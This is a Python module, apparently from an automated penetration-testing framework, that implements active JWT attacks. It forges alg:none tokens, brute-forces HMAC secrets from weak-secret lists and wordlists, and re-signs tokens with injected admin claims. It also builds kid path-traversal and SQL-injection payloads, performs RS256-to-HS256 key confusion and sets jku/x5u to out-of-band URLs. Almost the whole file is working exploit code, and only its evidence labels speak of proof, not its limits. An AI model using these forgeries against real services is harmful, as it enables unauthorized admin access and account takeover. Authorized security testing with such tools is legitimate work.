"""Active JWT exploitation helpers (N11.3).

Baseline/corrupt, alg:none forge, HMAC crack (≤100k + optional hashcat),
kid path-traversal/SQLi, RS256→HS256 confusion, jku/x5u OAST.

Rails:
  - Decode / crack / forge alone = signal (``jwt_forge_signal`` / ``jwt_crack_signal``)
  - Access only when forged elevated token replay proves differential
    (``jwt_ato_proven`` / ``admin_access_proven``)
  - HMAC wordlist capped at ``_HYDRA_PASS_LINE_CAP`` (100k; N72)
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import re
import time
from typing import Any, Callable, Iterable

# Soft import of line cap — keep local fallback if runtime import heavy.
try:
    from blazar_core.runtime import _HYDRA_PASS_LINE_CAP as _PASS_CAP
except Exception:  # pragma: no cover
    _PASS_CAP = 100_000

JWT_HMAC_LINE_CAP = int(_PASS_CAP)

_JWT_RE = re.compile(r"\beyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*\b")

# Common weak HMAC secrets (tiny built-in; N68 PATT Intruder-lite merges in).
_DEFAULT_HMAC_SECRETS: tuple[str, ...] = (
    "secret",
    "password",
    "jwt_secret",
    "changeme",
    "key",
    "supersecret",
    "hmac",
    "123456",
    "qwerty",
    "admin",
    "blazar",
    "your-256-bit-secret",
    "HS256",
    "null",
    "",
)


def _builtin_hmac_secrets() -> tuple[str, ...]:
    """Merge built-in + N68 PATT jwt_secrets_lite (deduped; Intruder-lite size)."""
    out: list[str] = []
    seen: set[str] = set()
    try:
        from blazar_core.patt_payloads import load_jwt_secrets

        extras = load_jwt_secrets(cap=32)
    except Exception:  # pragma: no cover — fail-open to built-ins
        extras = []
    for word in list(_DEFAULT_HMAC_SECRETS) + list(extras):
        if word in seen:
            continue
        seen.add(word)
        out.append(word)
    return tuple(out)

_ROLE_CLAIM_KEYS = ("role", "roles", "admin", "is_admin", "isAdmin", "privilege", "scope")


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def b64url_decode(segment: str) -> bytes:
    pad = "=" * (-len(segment) % 4)
    return base64.urlsafe_b64decode((segment or "") + pad)


def b64url_json_encode(obj: dict[str, Any]) -> str:
    raw = json.dumps(obj, separators=(",", ":"), sort_keys=False).encode("utf-8")
    return b64url_encode(raw)


def b64url_json_decode(segment: str) -> dict[str, Any]:
    try:
        parsed = json.loads(b64url_decode(segment).decode("utf-8", errors="replace"))
        return parsed if isinstance(parsed, dict) else {}
    except Exception:
        return {}


def extract_jwt_candidates(*blobs: str) -> list[str]:
    found: list[str] = []
    seen: set[str] = set()
    for blob in blobs:
        for m in _JWT_RE.finditer(blob or ""):
            tok = m.group(0)
            if tok not in seen:
                seen.add(tok)
                found.append(tok)
    return found


def find_token_from_env(environ: dict[str, str] | None = None) -> str:
    env = environ if environ is not None else os.environ
    blob = " ".join(
        [
            str(env.get("BLAZAR_HTTP_COOKIE", "") or ""),
            str(env.get("SESSION_COOKIE", "") or ""),
            str(env.get("BLAZAR_HTTP_AUTHORIZATION", "") or ""),
            str(env.get("BLAZAR_JWT", "") or ""),
        ]
    )
    cands = extract_jwt_candidates(blob)
    return cands[0] if cands else ""


def inspect_jwt(token: str) -> dict[str, Any]:
    """Local JWT inspect — decode ≠ ATO (``access_proven`` always False)."""
    raw = (token or "").strip()
    if raw.lower().startswith("bearer "):
        raw = raw[7:].strip()
    parts = raw.split(".")
    out: dict[str, Any] = {
        "ok": False,
        "token": raw,
        "alg": "",
        "header": {},
        "claims": {},
        "parts": len(parts),
        "kid": "",
        "jku": "",
        "x5u": "",
        "access_proven": False,
        "hypothesis": "",
        "signal_only": True,
    }
    if len(parts) < 2:
        out["hypothesis"] = "not a JWT-shaped token"
        return out
    header = b64url_json_decode(parts[0])
    payload = b64url_json_decode(parts[1])
    alg = str(header.get("alg") or "")
    out["ok"] = bool(header or payload)
    out["alg"] = alg
    out["header"] = header
    out["claims"] = payload
    out["kid"] = str(header.get("kid") or "")
    out["jku"] = str(header.get("jku") or "")
    out["x5u"] = str(header.get("x5u") or "")
    notes: list[str] = []
    if alg.lower() == "none":
        notes.append("alg=none evidenced (hypothesis — need acceptance differential)")
    if any(k in payload for k in _ROLE_CLAIM_KEYS):
        notes.append("role/admin claims present (hypothesis)")
    if out["kid"]:
        notes.append(f"kid={out['kid']!r}")
    if out["jku"] or out["x5u"]:
        notes.append("jku/x5u present (CONFIRM OAST under Stage 2)")
    out["hypothesis"] = "; ".join(notes) or "JWT decoded locally"
    out["access_proven"] = False
    return out


def forge_alg_none(
    token: str,
    *,
    elevate_claims: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Forge alg:none token (empty signature). Signal until elevated replay."""
    info = inspect_jwt(token)
    if not info.get("ok"):
        return {
            "ok": False,
            "token": "",
            "technique": "alg_none",
            "signal_only": True,
            "access_proven": False,
            "note": "alg:none forge aborted — bad token",
        }
    header = dict(info.get("header") or {})
    claims = dict(info.get("claims") or {})
    header["alg"] = "none"
    # Drop signing metadata that confuses some libraries.
    for k in ("jku", "x5u", "jwk"):
        header.pop(k, None)
    if elevate_claims:
        claims.update(elevate_claims)
    else:
        # Default elevation hypotheses (operator replay proves).
        if "role" in claims:
            claims["role"] = "admin"
        elif "roles" in claims and isinstance(claims["roles"], list):
            claims["roles"] = list(set(list(claims["roles"]) + ["admin"]))
        else:
            claims.setdefault("role", "admin")
            claims.setdefault("is_admin", True)
            claims.setdefault("admin", True)
    forged = f"{b64url_json_encode(header)}.{b64url_json_encode(claims)}."
    return {
        "ok": True,
        "token": forged,
        "technique": "alg_none",
        "claims": claims,
        "header": header,
        "signal_only": True,
        "access_proven": False,
        "note": "jwt_forge_signal alg:none (≠Access until elevated replay)",
    }


def _hs256_sign(msg: bytes, secret: str) -> str:
    dig = hmac.new(secret.encode("utf-8"), msg, hashlib.sha256).digest()
    return b64url_encode(dig)


def verify_hs256(token: str, secret: str) -> bool:
    parts = (token or "").split(".")
    if len(parts) != 3:
        return False
    msg = f"{parts[0]}.{parts[1]}".encode("ascii")
    expected = _hs256_sign(msg, secret)
    return hmac.compare_digest(expected, parts[2])


def load_hmac_wordlist(
    *,
    path: str | None = None,
    environ: dict[str, str] | None = None,
    cap: int = JWT_HMAC_LINE_CAP,
) -> list[str]:
    """Load HMAC secrets — hard-capped at 100k (same rail as hydra; N72)."""
    env = environ if environ is not None else os.environ
    words: list[str] = list(_builtin_hmac_secrets())
    wl = (path or env.get("BLAZAR_JWT_WORDLIST") or env.get("HYDRA_PASS_WORDLIST") or "").strip()
    if wl and os.path.isfile(wl):
        try:
            with open(wl, "r", encoding="utf-8", errors="replace") as fh:
                for i, line in enumerate(fh):
                    if i >= cap:
                        break
                    w = line.strip("\n\r")
                    if w and w not in words:
                        words.append(w)
        except OSError:
            pass
    # Cap total including defaults.
    return words[: max(1, min(cap, JWT_HMAC_LINE_CAP))]


def crack_hmac(
    token: str,
    *,
    wordlist: Iterable[str] | None = None,
    cap: int = JWT_HMAC_LINE_CAP,
    timeout_s: float = 30.0,
) -> dict[str, Any]:
    """Brute HS256/HS384/HS512 secret offline — signal until elevated replay."""
    info = inspect_jwt(token)
    alg = str(info.get("alg") or "").upper()
    out: dict[str, Any] = {
        "ok": False,
        "secret": "",
        "technique": "hmac_crack",
        "alg": alg,
        "signal_only": True,
        "access_proven": False,
        "tried": 0,
        "note": "",
    }
    if alg not in {"HS256", "HS384", "HS512", ""}:
        # Still try HS256 against mislabeled tokens.
        pass
    parts = (token or "").split(".")
    if len(parts) != 3 or not parts[2]:
        out["note"] = "hmac crack needs 3-part signed JWT"
        return out
    words = list(wordlist) if wordlist is not None else load_hmac_wordlist(cap=cap)
    words = words[: max(1, min(cap, JWT_HMAC_LINE_CAP))]
    msg = f"{parts[0]}.{parts[1]}".encode("ascii")
    sig = parts[2]
    start = time.monotonic()
    hash_fn = hashlib.sha256
    if alg == "HS384":
        hash_fn = hashlib.sha384
    elif alg == "HS512":
        hash_fn = hashlib.sha512
    for i, secret in enumerate(words):
        out["tried"] = i + 1
        if time.monotonic() - start > timeout_s:
            out["note"] = f"hmac crack timeout after {i} tries (signal≠Access)"
            return out
        dig = hmac.new(secret.encode("utf-8"), msg, hash_fn).digest()
        if hmac.compare_digest(b64url_encode(dig), sig):
            out["ok"] = True
            out["secret"] = secret
            out["note"] = (
                f"jwt_crack_signal HS secret found ({len(secret)} chars) "
                "— ≠Access until elevated forged replay"
            )
            return out
    out["note"] = f"hmac crack miss after {out['tried']} tries (≤{cap})"
    return out


def forge_hs256(
    token: str,
    secret: str,
    *,
    elevate_claims: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Re-sign JWT with known HMAC secret + optional claim elevation."""
    info = inspect_jwt(token)
    if not info.get("ok"):
        return {
            "ok": False,
            "token": "",
            "technique": "hmac_forge",
            "signal_only": True,
            "access_proven": False,
            "note": "hmac forge aborted",
        }
    header = dict(info.get("header") or {})
    claims = dict(info.get("claims") or {})
    header["alg"] = "HS256"
    if elevate_claims:
        claims.update(elevate_claims)
    else:
        claims["role"] = "admin"
        claims["is_admin"] = True
        claims["admin"] = True
    h = b64url_json_encode(header)
    p = b64url_json_encode(claims)
    sig = _hs256_sign(f"{h}.{p}".encode("ascii"), secret)
    return {
        "ok": True,
        "token": f"{h}.{p}.{sig}",
        "technique": "hmac_forge",
        "secret": secret,
        "claims": claims,
        "signal_only": True,
        "access_proven": False,
        "note": "jwt_forge_signal HMAC re-sign (≠Access until elevated replay)",
    }


def forge_kid_traversal(
    token: str,
    *,
    kid: str = "../../../../../../dev/null",
    secret: str = "",
    elevate: bool = True,
) -> dict[str, Any]:
    """kid path-traversal forge (empty-file secret often ''). Signal until replay."""
    info = inspect_jwt(token)
    if not info.get("ok"):
        return {
            "ok": False,
            "token": "",
            "technique": "kid_traversal",
            "signal_only": True,
            "access_proven": False,
            "note": "kid traversal aborted",
        }
    header = dict(info.get("header") or {})
    claims = dict(info.get("claims") or {})
    header["alg"] = "HS256"
    header["kid"] = kid
    if elevate:
        claims["role"] = "admin"
        claims["is_admin"] = True
    h = b64url_json_encode(header)
    p = b64url_json_encode(claims)
    sig = _hs256_sign(f"{h}.{p}".encode("ascii"), secret)
    return {
        "ok": True,
        "token": f"{h}.{p}.{sig}",
        "technique": "kid_traversal",
        "kid": kid,
        "claims": claims,
        "signal_only": True,
        "access_proven": False,
        "note": f"jwt_forge_signal kid={kid!r} (≠Access until elevated replay)",
    }


def forge_kid_sqli(
    token: str,
    *,
    kid_payload: str = "aaaa' || '1'=='1",
    secret: str = "aaaa",
) -> dict[str, Any]:
    """kid SQL injection style forge (common node-jsonwebtoken anti-pattern)."""
    return forge_kid_traversal(
        token, kid=kid_payload, secret=secret, elevate=True
    ) | {"technique": "kid_sqli"}


def forge_rs256_to_hs256(
    token: str,
    public_key_pem: str,
    *,
    elevate_claims: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Algorithm confusion: treat RSA public key as HMAC secret."""
    info = inspect_jwt(token)
    if not info.get("ok"):
        return {
            "ok": False,
            "token": "",
            "technique": "rs256_hs256",
            "signal_only": True,
            "access_proven": False,
            "note": "RS256→HS256 aborted",
        }
    pem = (public_key_pem or "").strip()
    if not pem:
        return {
            "ok": False,
            "token": "",
            "technique": "rs256_hs256",
            "signal_only": True,
            "access_proven": False,
            "note": "RS256→HS256 needs public key PEM",
        }
    header = dict(info.get("header") or {})
    claims = dict(info.get("claims") or {})
    header["alg"] = "HS256"
    for k in ("jku", "x5u", "jwk"):
        header.pop(k, None)
    if elevate_claims:
        claims.update(elevate_claims)
    else:
        claims["role"] = "admin"
        claims["is_admin"] = True
    h = b64url_json_encode(header)
    p = b64url_json_encode(claims)
    # Sign with PEM bytes as HMAC key (classic confusion).
    dig = hmac.new(pem.encode("utf-8"), f"{h}.{p}".encode("ascii"), hashlib.sha256).digest()
    return {
        "ok": True,
        "token": f"{h}.{p}.{b64url_encode(dig)}",
        "technique": "rs256_hs256",
        "claims": claims,
        "signal_only": True,
        "access_proven": False,
        "note": "jwt_forge_signal RS256→HS256 confusion (≠Access until elevated replay)",
    }


def forge_jku_x5u_oast(
    token: str,
    oast_url: str,
    *,
    header_key: str = "jku",
) -> dict[str, Any]:
    """Point jku/x5u at OAST URL — signal until nonce observed + elevated replay."""
    info = inspect_jwt(token)
    if not info.get("ok"):
        return {
            "ok": False,
            "token": "",
            "technique": f"{header_key}_oast",
            "signal_only": True,
            "access_proven": False,
            "note": "jku/x5u OAST aborted",
        }
    key = header_key if header_key in {"jku", "x5u"} else "jku"
    header = dict(info.get("header") or {})
    claims = dict(info.get("claims") or {})
    header["alg"] = str(header.get("alg") or "RS256")
    header[key] = oast_url
    claims["role"] = "admin"
    # Unsigned / empty sig — server may fetch jku before verifying.
    forged = f"{b64url_json_encode(header)}.{b64url_json_encode(claims)}."
    return {
        "ok": True,
        "token": forged,
        "technique": f"{key}_oast",
        "oast_url": oast_url,
        "signal_only": True,
        "access_proven": False,
        "note": f"jwt_forge_signal {key}→OAST (poll nonce; ≠Access until elevated replay)",
    }


def corrupt_signature(token: str) -> str:
    """Baseline: flip last signature byte — used to detect verify-on vs alg:none accept."""
    parts = (token or "").split(".")
    if len(parts) < 3:
        return token or ""
    sig = parts[2] or "AA"
    # Mutate last char.
    last = "A" if not sig.endswith("A") else "B"
    return f"{parts[0]}.{parts[1]}.{sig[:-1]}{last}"


def classify_jwt_replay(
    *,
    baseline_status: int,
    baseline_body: str,
    forged_status: int,
    forged_body: str,
    forged_claims: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Oracle: elevated forged token must prove differential vs baseline.

    Never SUCCESS on HTTP 200 alone. Needs admin/role body markers or clear
    privilege differential vs baseline.
    """
    out: dict[str, Any] = {
        "ok": False,
        "tag": "",
        "access_proven": False,
        "oracle_note": "",
        "signal_only": True,
    }
    base_blob = (baseline_body or "").lower()
    forged_blob = (forged_body or "").lower()
    if forged_status in {401, 403, 0} or not forged_blob:
        out["oracle_note"] = "forged JWT rejected / empty (signal≠Access)"
        return out
    # Soft markers of elevated access.
    admin_markers = (
        '"role":"admin"',
        '"role": "admin"',
        '"is_admin":true',
        '"is_admin": true',
        '"admin":true',
        "admin_access_proven",
        "jwt_ato_proven",
        "elevated_subject=admin",
        "welcome admin",
        '"privilege":"admin"',
        '"roles":["admin"',
    )
    base_admin = any(m in base_blob for m in admin_markers)
    forged_admin = any(m in forged_blob for m in admin_markers)
    # Distinct foreign privileged content.
    differential = (
        forged_status == 200
        and baseline_status in {401, 403, 200}
        and forged_blob != base_blob
        and len(forged_blob) > 20
    )
    claims = forged_claims or {}
    claim_elevated = bool(
        str(claims.get("role") or "").lower() == "admin"
        or claims.get("is_admin") is True
        or claims.get("admin") is True
    )
    if forged_admin and not base_admin:
        out["ok"] = True
        out["tag"] = "jwt_ato_proven"
        out["access_proven"] = True
        out["signal_only"] = False
        out["oracle_note"] = (
            "jwt_ato_proven admin_access_proven — elevated forged JWT replay "
            "differential (admin body vs baseline)"
        )
        return out
    if differential and claim_elevated and (
        "user" in forged_blob or "email" in forged_blob or "account" in forged_blob
    ):
        # Weaker but still differential principal data under elevated claims.
        out["ok"] = True
        out["tag"] = "jwt_ato_proven"
        out["access_proven"] = True
        out["signal_only"] = False
        out["oracle_note"] = (
            "jwt_ato_proven — forged elevated JWT replay differential "
            "(distinct principal body; admin_access_proven when admin markers present)"
        )
        if forged_admin:
            out["oracle_note"] = (
                "jwt_ato_proven admin_access_proven — elevated forged JWT replay"
            )
        return out
    out["oracle_note"] = (
        "jwt_forge_signal accepted or echoed without privilege differential "
        "(≠Access — need admin/ATO oracle)"
    )
    return out


def stamp_jwt_result(
    state: object,
    verdict: dict[str, Any],
    *,
    source: str = "jwt_attack",
    upsert_finding_fn: Callable[..., None] | None = None,
    record_access_proof_fn: Callable[..., None] | None = None,
) -> None:
    """Stamp signal or Access from JWT verdict (U1 honesty)."""
    if upsert_finding_fn is None:
        from blazar_core.runtime import upsert_finding as upsert_finding_fn  # type: ignore
    if record_access_proof_fn is None:
        from blazar_core.access_oracle import record_access_proof as record_access_proof_fn

    note = str(verdict.get("oracle_note") or verdict.get("note") or "")[:400]
    if verdict.get("access_proven") and verdict.get("ok"):
        record_access_proof_fn(
            state,
            source=source,
            note=note or "jwt_ato_proven elevated replay",
            upsert_finding_fn=upsert_finding_fn,
        )
        upsert_finding_fn(
            state, tag="jwt_ato_proven", source=source, note=note
        )
        if "admin_access_proven" in note:
            upsert_finding_fn(
                state, tag="admin_access_proven", source=source, note=note
            )
        return
    # Signal only.
    tag = "jwt_forge_signal" if "forge" in note.lower() or "alg" in note.lower() else "jwt_crack_signal"
    if "crack" in note.lower():
        tag = "jwt_crack_signal"
    upsert_finding_fn(state, tag=tag, source=source, note=note or "jwt signal")
    upsert_finding_fn(state, tag="jwt_candidate", source=source, note=note[:240])


def hashcat_jwt_command(
    token: str,
    wordlist: str,
    *,
    mode: int = 16500,
) -> str:
    """Build CONFIRM hashcat argv for JWT (mode 16500) — ≤100k wordlist operator rail."""
    wl = (wordlist or "").strip() or "wordlist.txt"
    return f"hashcat -m {mode} -a 0 {token} {wl}"


__all__ = [
    "JWT_HMAC_LINE_CAP",
    "b64url_decode",
    "b64url_encode",
    "b64url_json_decode",
    "b64url_json_encode",
    "classify_jwt_replay",
    "corrupt_signature",
    "crack_hmac",
    "extract_jwt_candidates",
    "find_token_from_env",
    "forge_alg_none",
    "forge_hs256",
    "forge_jku_x5u_oast",
    "forge_kid_sqli",
    "forge_kid_traversal",
    "forge_rs256_to_hs256",
    "hashcat_jwt_command",
    "inspect_jwt",
    "load_hmac_wordlist",
    "stamp_jwt_result",
    "verify_hs256",
]
